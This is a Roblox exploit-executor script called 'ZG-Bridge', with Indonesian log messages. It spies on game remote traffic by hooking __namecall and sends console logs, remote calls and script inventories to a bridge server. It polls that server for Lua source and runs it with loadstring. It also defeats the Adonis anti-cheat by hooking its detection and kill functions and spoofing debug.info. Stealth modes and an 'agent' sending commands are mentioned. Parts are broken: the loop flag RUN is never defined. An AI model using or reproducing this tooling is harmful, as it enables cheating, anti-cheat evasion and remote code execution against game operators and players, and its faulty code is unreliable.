local BRIDGE = "__BASE__"

local HttpService = game:GetService("HttpService")
local LogService = game:GetService("LogService")
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local LocalPlayer = Players.LocalPlayer

local CFG = (typeof(getgenv) == "function" and getgenv().ZG_CFG) or {}
local CFG_RECON = CFG.recon ~= false
local CFG_SPY_OUT = CFG.spy_out == true
local CFG_BIND_IN = tonumber(CFG.bind_incoming) or 0
local CFG_POLL = tonumber(CFG.poll) or 5
local CFG_CMD = CFG.cmd ~= false
local CFG_SPY_OUT = CFG.spy_out == true

if getgenv().ZG_BRIDGE_LOADED then
    warn("[ZG-Bridge] sudah jalan, skip")
    return
end
getgenv().ZG_BRIDGE_LOADED = true

local CONSOLE = {}
local ERRORS = {}
local REMOTES_LOG = {}
local INCOMING_CONNECTIONS = {}

local WARN_COUNT = {}

local function safe(label, fn, ...)
    return xpcall(fn, function(e)
        WARN_COUNT[label] = (WARN_COUNT[label] or 0) + 1
        local c = WARN_COUNT[label]
        if c == 1 or c % 20 == 0 then
            warn("[ZG-Bridge] " .. label .. " #" .. c .. ": " .. tostring(e) .. "\n" .. debug.traceback(tostring(e), 2))
        end
        return e
    end, ...)
end

local function push(t, item, cap)
    table.insert(t, item)
    while #t > cap do
        table.remove(t, 1)
    end
end

local function valToStr(v, depth)
    depth = depth or 0
    local tv = typeof(v)
    if tv == "Instance" then
        return pcall(function() return v:GetFullName() end) and v:GetFullName() or tostring(v)
    elseif tv == "string" then
        return v
    elseif tv == "CFrame" or tv == "Vector3" or tv == "Color3" or tv == "EnumItem" or tv == "NumberRange" or tv == "UDim2" or tv == "UDim" then
        return tostring(v)
    elseif tv == "table" and depth < 2 then
        local parts = {}
        for k, val in pairs(v) do
            parts[#parts + 1] = tostring(k) .. "=" .. valToStr(val, depth + 1)
        end
        return "{" .. table.concat(parts, ",") .. "}"
    end
    return tostring(v)
end

local function argsToStr(...)
    local out = {}
    local n = select("#", ...)
    for i = 1, n do
        out[#out + 1] = valToStr((select(i, ...)))
    end
    return out
end

local function logRemote(dir, remote, method, args)
    local name = "unknown"
    safe("remote-name", function()
        name = remote:GetFullName()
    end)
    push(REMOTES_LOG, { dir = dir, remote = name, method = method, args = args, t = os.clock() }, 200)
end

local function httpGet(url)
    local send = request or http_request or (syn and syn.request) or (http and http.request)
    if send then
        local r = send({ Url = url, Method = "GET" })
        return r and r.Body
    end
    return game:HttpGet(url)
end

local function httpPostJson(url, body)
    local send = request or http_request or (syn and syn.request) or (http and http.request)
    if send then
        send({ Url = url, Method = "POST", Headers = { ["Content-Type"] = "application/json" }, Body = body })
        return true
    end
    HttpService:PostAsync(url, body, Enum.HttpContentType.ApplicationJson)
    return true
end

local function encode(data)
    local ok, res = safe("json-encode", function()
        return HttpService:JSONEncode(data)
    end)
    return ok and res or "{}"
end

local function scanRemotes(container)
    local found = {}
    safe("scan " .. tostring(container), function()
        for _, d in ipairs(container:GetDescendants()) do
            if d:IsA("RemoteEvent") or d:IsA("RemoteFunction") or d:IsA("UnreliableRemoteEvent") or d:IsA("RemoteFunction") then
                found[#found + 1] = { name = d:GetFullName(), class = d.ClassName }
            end
        end
    end)
    return found
end

local function hookIncoming(remote)
    if not remote:IsA("RemoteEvent") and not remote:IsA("UnreliableRemoteEvent") then
        return
    end
    safe("incoming-bind " .. remote.Name, function()
        INCOMING_CONNECTIONS[remote] = remote.OnClientEvent:Connect(function(...)
            local okA, a = safe("spy-in-args", argsToStr, ...)
            if okA then
                safe("spy-in-log", logRemote, "in", remote, "OnClientEvent", a)
            end
        end)
    end)
end

local function doRecon()
    local info = {
        placeId = 0,
        jobId = "",
        player = LocalPlayer and LocalPlayer.Name or "?",
        userId = 0,
        client = true,
        server = false,
        executor = "unknown",
    }
    safe("info-basic", function()
        info.placeId = game.PlaceId
        info.jobId = game.JobId
        info.userId = LocalPlayer.UserId
        info.client = RunService:IsClient()
        info.server = RunService:IsServer()
    end)
    safe("identifyexecutor", function()
        if identifyexecutor then
            info.executor = tostring(identifyexecutor())
        end
    end)
    local containers = {}
    safe("containers", function()
        containers = { game:GetService("ReplicatedStorage"), workspace, LocalPlayer and LocalPlayer:FindFirstChildOfClass("PlayerScripts") }
    end)
    local remotes, total = {}, 0
    for _, c in ipairs(containers) do
        if c then
            local list = scanRemotes(c)
            total = total + #list
            for i, r in ipairs(list) do
                if i <= 60 then
                    remotes[#remotes + 1] = r
                end
            end
        end
    end
    info.remoteCount = total
    return info, remotes
end

local function bindRemoteByPath(path)
    local ok, inst = pcall(function()
        return game:FindFirstChild(path, true)
    end)
    if ok and inst then
        hookIncoming(inst)
        return true
    end
    return false
end

local function setupHooks()
    safe("console-hook", function()
        LogService.MessageOut:Connect(function(msg, mtype)
            if mtype == Enum.MessageType.Error then
                push(ERRORS, msg, 50)
            end
            push(CONSOLE, tostring(mtype) .. "|" .. msg, 100)
        end)
    end)
    if not CFG_SPY_OUT then
        warn("[ZG-Bridge] spy_out=off (stealth)")
        return
    end
    safe("namecall-hook", function()
        if not hookmetamethod then
            warn("[ZG-Bridge] hookmetamethod tidak ada, spy keluar nonaktif")
            return
        end
        local mt = getrawmetatable(game)
        local old = hookmetamethod(game, "__namecall", newcclosure(function(self, ...)
            local m = getnamecallmethod()
            if m == "FireServer" or m == "InvokeServer" then
                local okA, a = safe("spy-out-args", argsToStr, ...)
                if okA then
                    safe("spy-out-log", logRemote, "out", self, m, a)
                end
            end
            return old(self, ...)
        end))
        return old
    end)
end

local function telemetry()
    return {
        type = "tick",
        info = {
            placeId = game.PlaceId,
            jobId = game.JobId,
            player = LocalPlayer and LocalPlayer.Name or "?",
            ping = LocalPlayer and LocalPlayer.GetNetworkPing and math.floor(LocalPlayer:GetNetworkPing() * 1000) or 0,
        },
        console = { #CONSOLE > 15 and "..." or nil, table.unpack(CONSOLE, math.max(1, #CONSOLE - 14)) },
        errors = ERRORS,
        remotes = REMOTES_LOG,
    }
end

local function cmdLoop()
    local fails = 0
    while RUN do
        local okC, src = safe("cmd-poll", function()
            return httpGet(BRIDGE .. "/zg/cmd")
        end)
        if okC and type(src) == "string" and #src > 0 then
            fails = 0
            local fn, loadErr = loadstring(src)
            if not fn then
                push(ERRORS, "cmd load error: " .. tostring(loadErr), 50)
                httpPostJson(BRIDGE .. "/zg/telemetry", encode({ type = "exec", ok = false, error = tostring(loadErr), src = src }))
            else
                local ok, res = xpcall(fn, function(e)
                    return debug.traceback(tostring(e), 2)
                end)
                httpPostJson(BRIDGE .. "/zg/telemetry", encode({ type = "exec", ok = ok, result = valToStr(res), src = src }))
            end
        elseif src == nil then
            fails = fails + 1
        end
        task.wait(fails > 0 and math.min(2 * fails, 30) or 2)
    end
end

local function teleLoop()
    local fails = 0
    while RUN do
        local ok, err = safe("telemetry-post", function()
            httpPostJson(BRIDGE .. "/zg/telemetry", encode(telemetry()))
        end)
        if not ok then
            push(ERRORS, "tele-loop: " .. tostring(err), 50)
            fails = fails + 1
        else
            fails = 0
        end
        task.wait(fails > 0 and math.min(CFG_POLL * fails, 60) or CFG_POLL)
    end
end

local function antiAdonis()
    if not (getgc and setthreadidentity and hookfunction and getrenv and newcclosure) then
        warn("[ZG-Bridge] anti-adonis: executor kurang globals, skip")
        return
    end
    safe("anti-adonis", function()
        local _d = false
        local _x, _y
        setthreadidentity(2)
        for _, v in getgc(true) do
            if typeof(v) == "table" then
                local a = rawget(v, "Detected")
                local b = rawget(v, "Kill")
                if typeof(a) == "function" and not _x then
                    _x = a
                    hookfunction(_x, function(c, f, n)
                        if c ~= "_" and _d then
                            print("[ZG-Bridge] adonis flagged | " .. tostring(c) .. " | " .. tostring(f))
                        end
                        return true
                    end)
                end
                if rawget(v, "Variables") and rawget(v, "Process") and typeof(b) == "function" and not _y then
                    _y = b
                    hookfunction(_y, function(f)
                        if _d then
                            print("[ZG-Bridge] adonis tried to kill: " .. tostring(f))
                        end
                    end)
                end
            end
        end
        if not (_x and _y) then
            setthreadidentity(7)
            print("[ZG-Bridge] bukan pola Adonis (Detected=" .. tostring(_x ~= nil) .. " Kill=" .. tostring(_y ~= nil) .. "), tidak meng-hook apa pun")
            return
        end
        if _x then
            local _oinfo = getrenv().debug.info
            hookfunction(getrenv().debug.info, newcclosure(function(...)
                local a, f = ...
                if a == _x then
                    return coroutine.yield(coroutine.running())
                end
                return _oinfo(...)
            end))
        end
        setthreadidentity(7)
        print("[ZG-Bridge] anti-adonis armed | Detected=" .. tostring(_x ~= nil) .. " Kill=" .. tostring(_y ~= nil))
    end)
end

local function doStructure()
    local out = { nilInstances = {}, scripts = {}, sourceCapable = false }
    safe("getnilinstances", function()
        if getnilinstances then
            for _, d in ipairs(getnilinstances()) do
                if #out.nilInstances < 120 then
                    out.nilInstances[#out.nilInstances + 1] = { name = d.Name, class = d.ClassName }
                else
                    out.nilTruncated = true
                end
            end
            out.nilCount = #getnilinstances()
        end
    end)
    safe("source-capable", function()
        local ls = LocalPlayer and LocalPlayer:FindFirstChildOfClass("PlayerScripts")
        local probe = ls and ls:FindFirstChildOfClass("LocalScript") or game:GetService("ReplicatedStorage"):FindFirstChildOfClass("ModuleScript")
        if probe then
            local okS = pcall(function()
                return #tostring(probe.Source) > 0
            end)
            out.sourceCapable = okS or (typeof(decompile) == "function")
        end
    end)
    safe("script-inventory", function()
        local containers = { LocalPlayer and LocalPlayer:FindFirstChildOfClass("PlayerScripts"), game:GetService("ReplicatedStorage"), game:GetService("ReplicatedFirst") }
        for _, c in ipairs(containers) do
            if c then
                for _, d in ipairs(c:GetDescendants()) do
                    if d:IsA("LocalScript") or d:IsA("ModuleScript") or d:IsA("Script") then
                        if #out.scripts < 150 then
                            out.scripts[#out.scripts + 1] = { path = d:GetFullName(), class = d.ClassName }
                        else
                            out.scriptsTruncated = true
                        end
                    end
                end
            end
        end
    end)
    return out
end

local main = {}
function main.run()
    if CFG.adonis == true then
        antiAdonis()
    end
    setupHooks()
    local info, remotes = { remoteCount = 0, executor = "n/a", recon = CFG_RECON }, {}
    if CFG_RECON then
        local okR, i2, r2 = safe("doRecon", doRecon)
        if okR then
            info, remotes = i2, r2
            local idx = 0
            for _, r in ipairs(remotes) do
                idx = idx + 1
                if idx >= CFG_BIND_IN then break end
                bindRemoteByPath(r.name)
            end
        end
    else
        warn("[ZG-Bridge] recon=off (stealth) — tunggu cmd dari agent")
    end
    print("[ZG-Bridge] ready | executor: " .. tostring(info.executor) .. " | remotes: " .. tostring(info.remoteCount))
    safe("hello", function()
        httpPostJson(BRIDGE .. "/zg/telemetry", encode({ type = "hello", cfg = { recon = CFG_RECON, spy_out = CFG_SPY_OUT, bind_in = CFG_BIND_IN, poll = CFG_POLL }, info = info, remotes = remotes }))
    end)
    if CFG_CMD then
        task.spawn(cmdLoop)
    end
    safe("structure-post", function()
        httpPostJson(BRIDGE .. "/zg/telemetry", encode({ type = "structure", data = doStructure() }))
    end)
    task.spawn(teleLoop)
    task.spawn(function()
        task.wait(8)
        safe("diag-post", function()
            httpPostJson(BRIDGE .. "/zg/telemetry", encode({
                type = "diag",
                loopsAlive = true,
                console = CONSOLE,
                errors = ERRORS,
            }))
        end)
    end)
end

safe("main", main.run)
